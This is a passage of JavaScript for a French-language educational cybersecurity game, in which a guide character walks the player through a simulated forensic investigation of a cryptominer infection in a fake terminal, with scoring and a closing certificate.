  line.textContent = personalize(text);
  term().appendChild(line);
  scrollTermToBottom();
}
function printCmd(cmd) {
  const line = document.createElement('div');
  line.className = 'line';
  line.innerHTML = `<span class="prompt">${escapeHtml(getPrompt())}</span> <span class="cmd">${escapeHtml(cmd)}</span>`;
  term().appendChild(line);
  scrollTermToBottom();
}
function scrollTermToBottom() {
  const t = term();
  t.scrollTop = t.scrollHeight;
}
async function streamLines(lines, delay=40) {
  for (const l of lines) {
    printLine(l.t, l.c);
    if (l.t.length > 0) await wait(delay);
  }
}

function escapeHtml(s) {
  return String(s).replace(/[&<>"]/g, c => ({'&':'&amp;','<':'&lt;','>':'&gt;','"':'&quot;'}[c]));
}
function escapeAttr(s) {
  return String(s).replace(/"/g, '&quot;');
}

/* Remplace les "alex" / "Alex" par le pseudo de l'utilisateur dans tous les textes affichés. */
function personalize(s, display = STATE.agentName) {
  if (!STATE.agentName) return s;
  const lower = (STATE.agentName || '').toLowerCase().replace(/[^a-z0-9_-]/g, '');
  if (!lower) return s;
  return String(s)
    .replace(/\bAlex\b/g, () => display)
    .replace(/\balex\b/g, lower);
}

/* Construit le prompt selon l'état (avant/après SSH) et le pseudo */
function getPrompt() {
  const lower = (STATE.agentName || 'alex').toLowerCase().replace(/[^a-z0-9_-]/g, '') || 'alex';
  const host = STATE.connected ? 'forensic' : 'home';
  return `${lower}@${host}:~$`;
}
function refreshPrompt() {
  const el = $('#promptPrefix');
  if (el) el.textContent = getPrompt();
}

/* =========================================================
   LÉA PANEL — affichage + chips de commandes cliquables
   ========================================================= */
function setLea(html) {
  const el = $('#leaMsg');
  el.style.animation = 'none';
  el.offsetHeight;
  el.style.animation = '';
  el.innerHTML = personalize(html, escapeHtml(STATE.agentName));
  el.parentElement.scrollTop = 0;
  wireCmdChips();
}

function renderCmdList(commands) {
  if (!commands || !commands.length) return '';
  // Shuffle pour que la bonne réponse ne soit pas toujours en première position
  const shuffled = [...commands].sort(() => Math.random() - 0.5);
  let html = '<ul class="cmd-list">';
  for (const c of shuffled) {
    html += `<li><code class="cmd-chip" data-cmd="${escapeAttr(c.cmd)}" title="Cliquer pour coller dans le terminal">${escapeHtml(c.cmd)}</code></li>`;
  }
  html += '</ul>';
  html += '<p class="cmd-prompt">Teste-les — je te guide selon le résultat. Le panneau de droite expliquera la commande que tu tapes.</p>';
  return html;
}

function wireCmdChips() {
  document.querySelectorAll('#leaMsg .cmd-chip').forEach(chip => {
    chip.onclick = () => {
      const input = $('#termInput');
      input.value = chip.dataset.cmd;
      input.focus();
    };
  });
}

/* =========================================================
   PANNEAU DROIT — mini-cours dynamique ACCUMULATIF
   - Par défaut : objectif de la mission + placeholder
   - Chaque commande tapée ajoute une entrée qui RESTE visible
   - À la bonne réponse : récap complet (toutes les commandes) + bouton Continuer
   ========================================================= */
function resetExplainPanel() {
  const step = STEPS[STATE.stepIndex];
  if (!step) return;
  $('#explainMission').textContent = `Mission ${STATE.stepIndex + 1}${step.alert ? ' — ' + step.alert : ''}`;
  $('#explainGoalText').textContent = step.goal;
  $('#explainEntries').innerHTML = `<p class="explain-placeholder">Tape une commande dans le terminal — son explication s'affichera ici et sera conservée.</p>`;
}

function appendExplainEntry(cmd) {
  const entries = $('#explainEntries');
  // Retire le placeholder initial
  const placeholder = entries.querySelector('.explain-placeholder');
  if (placeholder) placeholder.remove();
  // Évite les doublons si l'utilisateur retape la même commande
  const existing = entries.querySelector(`[data-cmd-id="${escapeAttr(cmd.cmd)}"]`);
  if (existing) { existing.scrollIntoView({behavior:'smooth',block:'center'}); return; }

  const div = document.createElement('div');
  div.className = 'explain-entry ' + (cmd.advances ? 'correct' : 'neutral');
  div.dataset.cmdId = cmd.cmd;
  div.innerHTML = `
    <div class="entry-header">
      <code>${escapeHtml(cmd.cmd)}</code>
      <span class="entry-tag">${cmd.advances ? '✅ Avance l\'enquête' : 'ℹ️ valide mais pas utile ici'}</span>
    </div>
    <p class="entry-desc">${escapeHtml(cmd.desc)}</p>
  `;
  entries.appendChild(div);
  div.scrollIntoView({behavior:'smooth', block:'end'});
}

function revealFullRecapAndGate() {
  const step = STEPS[STATE.stepIndex];
  if (!step) return;
  const entries = $('#explainEntries');

  // Ajoute un séparateur de récap
  const sep = document.createElement('div');
  sep.className = 'explain-recap-header';
  sep.innerHTML = `
    <h4>🎓 Récap complet de la mission</h4>
    <p>Voici toutes les commandes qui étaient possibles pour cette mission. Lis le récap avant de passer à la suivante.</p>
  `;
  entries.appendChild(sep);

  // Ajoute chaque commande non-encore-tapée
  step.commands.forEach(c => {
    if (entries.querySelector(`[data-cmd-id="${escapeAttr(c.cmd)}"]`)) return; // déjà affichée
    const div = document.createElement('div');
    div.className = 'explain-entry not-tried ' + (c.advances ? 'correct' : 'alt');
    div.dataset.cmdId = c.cmd;
    div.innerHTML = `
      <div class="entry-header">
        <code>${escapeHtml(c.cmd)}</code>
        <span class="entry-tag">${c.advances ? '✅ bonne réponse' : '↳ alternative'}</span>
      </div>
      <p class="entry-desc">${escapeHtml(c.desc)}</p>
    `;
    entries.appendChild(div);
  });

  // Bouton Continuer obligatoire
  const btn = document.createElement('button');
  btn.className = 'explain-continue-btn';
  btn.textContent = '✅ J\'ai lu — mission suivante ▶';
  btn.onclick = proceedToNextMission;
  entries.appendChild(btn);
  btn.scrollIntoView({behavior:'smooth', block:'end'});
}

function proceedToNextMission() {
  const match = STATE.pendingAdvance;
  if (!match) return;
  STATE.pendingAdvance = null;

  const step = STEPS[STATE.stepIndex];
  addScore(step.score);
  STATE.stepIndex++;
  $('#stepNum').textContent = Math.min(STATE.stepIndex + 1, STEPS.length);
  updateHud();

  if (match.end || STATE.stepIndex >= STEPS.length) {
    goto('end');
    return;
  }

  const next = STEPS[STATE.stepIndex];
  const leaHtml = (match.onAdvance || '') + (next ? next.intro + renderCmdList(next.commands) : '');
  setLea(leaHtml);
  resetExplainPanel();
  $('#termInput').focus();
}

/* =========================================================
   FLOW
   ========================================================= */
async function bootTerminal() {
  term().innerHTML = '';
  STATE.connected = false;
  STATE.awaitingPassword = false;
  refreshPrompt();
  const motd = [
    '',
    '==================================================',
    '       FORENSIC — Investigation Terminal v3.4.7',
    '       Local machine: alex@home',
    '       Date: 2026-04-22 · 09:14:32',
    '==================================================',
    '',
  ];
  for (const l of motd) { printLine(l, 'motd'); await wait(50); }
  await wait(200);
  printLine('⚠️  ALERT: unauthorized SSH connections detected', 'alert');
  await wait(150);
  printLine('⚠️  ALERT: anomalous process (PID 31337, 98.4% CPU)', 'alert');
  await wait(150);
  printLine('⚠️  ALERT: 1 unread email flagged suspicious', 'alert');
  await wait(250);
  printLine('', '');
  printLine('📨 @WhiteRabbit t\'a envoyé un briefing. Pour la rejoindre :', 'info');
  printLine('   $ ssh whiterabbit@forensic', 'output');
  printLine('', '');

  $('#stepNum').textContent = '1';
  $('#stepTotal').textContent = STEPS.length;

  // Bulle Léa (avant connexion) : instructions d'accueil personnalisées
  setLea(`<p>🐰 Salut <strong>${escapeHtml(STATE.agentName || 'Alex')}</strong> ! <strong>Léa&lt;3</strong> est sur la plateforme forensic.</p>
          <p>Connecte-toi via SSH pour rejoindre la session :</p>
          <ul class="cmd-list"><li><code class="cmd-chip" data-cmd="ssh whiterabbit@forensic">ssh whiterabbit@forensic</code></li></ul>
          <p class="cmd-prompt">Psst — le mot de passe que je t'ai donné, c'est <strong style="color:#fbbf24">Les hacker</strong>.</p>`);

  // Panneau droit minimal pour l'instant
  $('#explainMission').textContent = 'Connexion SSH';
  $('#explainGoalText').textContent = 'Te connecter à la plateforme forensic de WhiteRabbit.';
  $('#explainEntries').innerHTML = `<p class="explain-placeholder">Tape <code>ssh whiterabbit@forensic</code> pour démarrer la session.</p>`;
  $('#termInput').focus();
}

async function onSubmit(e) {
  e.preventDefault();
  const input = $('#termInput');
  const raw = input.value.trim();
  if (!raw) return;
  // Si on attend le mdp, on masque l'affichage
  if (STATE.awaitingPassword) {
    input.value = '';
    printCmd('*'.repeat(Math.min(12, raw.length)));
    STATE.cmdCount++;
    await handlePassword(raw);
    return;
  }
  input.value = '';
  printCmd(raw);
  STATE.cmdCount++;

  // ======== Phase PRÉ-CONNEXION : l'utilisateur doit SSH d'abord ========
  if (!STATE.connected) {
    if (raw === 'clear') { term().innerHTML = ''; return; }
    if (raw === 'help') {
      printLine("Pour démarrer la session, tape : ssh whiterabbit@forensic", 'comment');
      return;
    }
    if (/^ssh\s+whiterabbit@forensic$/i.test(raw)) {
      await wait(200);
      printLine("The authenticity of host 'forensic (10.0.0.42)' can't be established.", 'comment');
      printLine("ED25519 key fingerprint is SHA256:X9v8LeA+WhiteRabbit3",  'comment');
      printLine("Are you sure you want to continue? yes", 'output');
      await wait(300);
      printLine("Warning: Permanently added 'forensic' (ED25519) to the list of known hosts.", 'comment');
      printLine("whiterabbit@forensic's password:", 'info');
      STATE.awaitingPassword = true;
      return;
    }
    // Toute autre commande avant SSH
    printLine(`bash: ${raw.split(' ')[0]}: command not found`, 'fail');
    printLine(`💡 La seule commande utile ici : \`ssh whiterabbit@forensic\``, 'comment');
    return;
  }

  // ======== Phase CONNECTÉ : missions normales ========
  // Built-ins toujours dispo
  if (raw === 'clear') { term().innerHTML = ''; return; }
  if (raw === 'help') {
    const step = STEPS[STATE.stepIndex];
    if (step) {
      printLine('Commandes possibles pour cette mission :', 'info');
      step.commands.forEach(c => printLine(`  ${c.cmd}   — ${c.shortDesc}`, 'comment'));
    }
    return;
  }
  if (raw === 'whoami') { printLine('alex', 'output'); return; }
  if (raw === 'pwd') { printLine('/home/alex', 'output'); return; }
  if (raw === 'ls' || raw === 'ls -la') {
    printLine('Documents/  Downloads/  .config/  .ethereum/  Facture_9842_URGENT.pdf.xlsm  generate-report.sh', 'output');
    return;
  }

  const step = STEPS[STATE.stepIndex];
  if (!step) return;

  const match = step.commands.find(c => c.accept.test(raw));

  if (!match) {
    printLine(`bash: ${raw.split(' ')[0]}: command not found`, 'fail');
    printLine(`💡 Regarde les commandes proposées par @WhiteRabbit (ou tape \`help\`).`, 'comment');
    if (window.CYBER) CYBER.playFail();
    input.focus();
    return;
  }

  // Si une bonne réponse est déjà en attente de validation, on ignore les nouvelles commandes
  if (STATE.pendingAdvance) {
    printLine('', '');
    printLine(`💭 @WhiteRabbit : Clique sur "J'ai lu — mission suivante" dans le mini-cours à droite pour continuer.`, 'comment');
    return;
  }

  // Stream la sortie réaliste de la commande tapée
  await wait(120);
  await streamLines(match.out, 22);

  // Ajoute l'explication de cette commande au mini-cours (accumulé)
  appendExplainEntry(match);

  if (match.advances) {
    // Capture du nom pour la mission register
    if (match.captureName) {
      const m = raw.match(/^register\s+(.+)/i);
      if (m) STATE.agentName = m[1].trim().slice(0, 30);
    }

    // On ne passe PAS immédiatement à la mission suivante —
    // on révèle le récap complet et on attend que le joueur clique Continuer.
    STATE.pendingAdvance = match;
    await wait(400);
    revealFullRecapAndGate();
    setLea(`<p>✅ <strong>Bravo</strong> — c'était la bonne commande !</p>
            <p>📚 Lis le <strong>récap complet</strong> dans le mini-cours à droite (toutes les commandes qui étaient possibles sont expliquées), puis clique <em>« J'ai lu — mission suivante »</em>.</p>`);
  } else {
    // Commande valide mais ne fait pas avancer — Léa explique
    printLine('', '');
    printLine(`💭 @WhiteRabbit : Hmm, la commande \`${match.cmd}\` sert à ${match.desc}, mais ici ça ne nous aide pas. Essaie une autre — l'explication reste dans le mini-cours à droite.`, 'comment');
    if (window.CYBER) CYBER.playFail();
  }
  input.focus();
}

/* Gestion du mot de passe SSH */
async function handlePassword(raw) {
  // Accept : "Les hacker", "leshacker", "les hacker", insensible à la casse et aux espaces
  const norm = raw.toLowerCase().replace(/\s+/g, '');
  if (norm === 'leshacker' || norm === 'lesh4cker') {
    STATE.awaitingPassword = false;
    STATE.connected = true;
    refreshPrompt();
    await wait(300);
    printLine(`Access granted. Welcome to forensic, ${STATE.agentName || 'analyst'}.`, 'ok');
    await wait(200);
    printLine('Last login: Mon Apr 22 03:42:17 from 185.220.101.45', 'warn');
    await wait(150);
    printLine('', '');
    printLine('[ Canal chiffré E2E établi avec @WhiteRabbit ]', 'info');
    printLine('', '');
    printLine('Tape `help` à tout moment pour revoir les commandes proposées.', 'comment');
    printLine('', '');

    // Démarrage de la première mission
    const first = STEPS[0];
    setLea(first.intro + renderCmdList(first.commands));
    resetExplainPanel();
    $('#termInput').focus();
  } else {
    STATE.awaitingPassword = false;
    await wait(300);
    printLine('Permission denied, please try again.', 'fail');
    printLine('', '');
    printLine("Tape à nouveau `ssh whiterabbit@forensic` pour réessayer.", 'comment');
    $('#termInput').focus();
  }
}

/* =========================================================
   SCREENS
   ========================================================= */
function goto(key) {
  $$('.screen').forEach(s => s.classList.remove('active'));
  const map = { home:'screen-home', terminal:'screen-terminal', end:'screen-end' };
  document.getElementById(map[key]).classList.add('active');
  window.scrollTo({ top:0, behavior:'smooth' });
  if (key === 'terminal') bootTerminal();
  else if (key === 'end') showDiploma();
}

function showDiploma() {
  const name = STATE.agentName || 'Anonyme';
  $('#diplomaName').textContent = 'Analyste — ' + name;
  $('#finalScore').textContent = STATE.score;
  $('#finalCmd').textContent = STATE.cmdCount;
  $('#finalRank').textContent = rank();
  $('#diplomaDate').textContent = 'Signé le ' + new Date().toLocaleDateString('fr-FR',{day:'numeric',month:'long',year:'numeric'});

  $('#diplomaReport').textContent =
`╔════════════════════════════════════════════════╗
║  POST-MORTEM — Session forensic                ║
╠════════════════════════════════════════════════╣
║  Analyste        : ${name.padEnd(28)}║
║  Commandes       : ${String(STATE.cmdCount).padEnd(28)}║
║  Score           : ${String(STATE.score).padEnd(28)}║
║                                                ║
║  Vecteur initial : PDF macro (double extension)║
║  IP attaquant    : 185.220.101.45 (Tor)        ║
║  Malware         : XMRig (PID 31337)           ║
║  Crypto perdue   : 4 ETH → Santos Exchange     ║
║                                                ║
║  Mitigations OK  : kill + ufw + passwd + 2FA   ║
║                                                ║
║  Status finale   : SYSTEM SECURED 🔒           ║
╚════════════════════════════════════════════════╝`;
}

function rank() {
  const s = STATE.score;
  if (s >= 230) return 'Or';
  if (s >= 180) return 'Argent';
  if (s >= 120) return 'Bronze';
  return 'Honorable';
}

/* =========================================================
   INIT
   ========================================================= */
document.addEventListener('DOMContentLoaded', () => {
  updateHud();

  if (window.CYBER) {
    CYBER.mountVolumeWidget('#volumeSlot');
    CYBER.playIntro('../assets/FinalFinalrender8.mp4');
  }

  // Le bouton "Commencer" ouvre d'abord la popup WhiteRabbit
  $('#btnStart').onclick = () => {
    $('#wrPopup').classList.remove('hidden');
    setTimeout(() => $('#wrName').focus(), 100);
  };

  // Active le bouton "Ouvrir le terminal" quand le nom fait ≥ 2 caractères
  const wrName = $('#wrName');
  const btnOpen = $('#btnOpenTerminal');
  wrName.addEventListener('input', () => {
    btnOpen.disabled = wrName.value.trim().length < 2;
  });
  wrName.addEventListener('keydown', e => {
    if (e.key === 'Enter' && !btnOpen.disabled) btnOpen.click();
  });

  btnOpen.onclick = () => {
    const v = wrName.value.trim();
    if (v.length < 2) return;
    STATE.agentName = v;
    $('#wrPopup').classList.add('hidden');
    showHud();
    goto('terminal');
  };

  $('#termForm').onsubmit = onSubmit;

  // Bouton retour accueil
  const exitModal = $('#exitModal');
  $('#btnHome').onclick = () => exitModal.classList.remove('hidden');
  $('#exitCancel').onclick = () => exitModal.classList.add('hidden');
  $('#exitConfirm').onclick = () => CYBER.exit();
  exitModal.onclick = e => { if (e.target === exitModal) exitModal.classList.add('hidden'); };
  document.addEventListener('keydown', e => {
    if (e.key === 'Escape' && !exitModal.classList.contains('hidden')) exitModal.classList.add('hidden');
  });

  $('#btnReplay').onclick = () => {
    STATE.score = 0;
    STATE.stepIndex = 0;
    STATE.cmdCount = 0;
    STATE.agentName = '';
    STATE.wrongAttempts = 0;
    STATE.pendingAdvance = null;
    STATE.connected = false;
    STATE.awaitingPassword = false;
    updateHud();
    $('#hud').classList.add('hidden');
    goto('home');
  };

  // Focus input on terminal click
  document.addEventListener('click', e => {
    if (e.target.closest('.terminal') && !e.target.closest('.terminal-prompt')) {
      $('#termInput').focus();
    }
  });
});
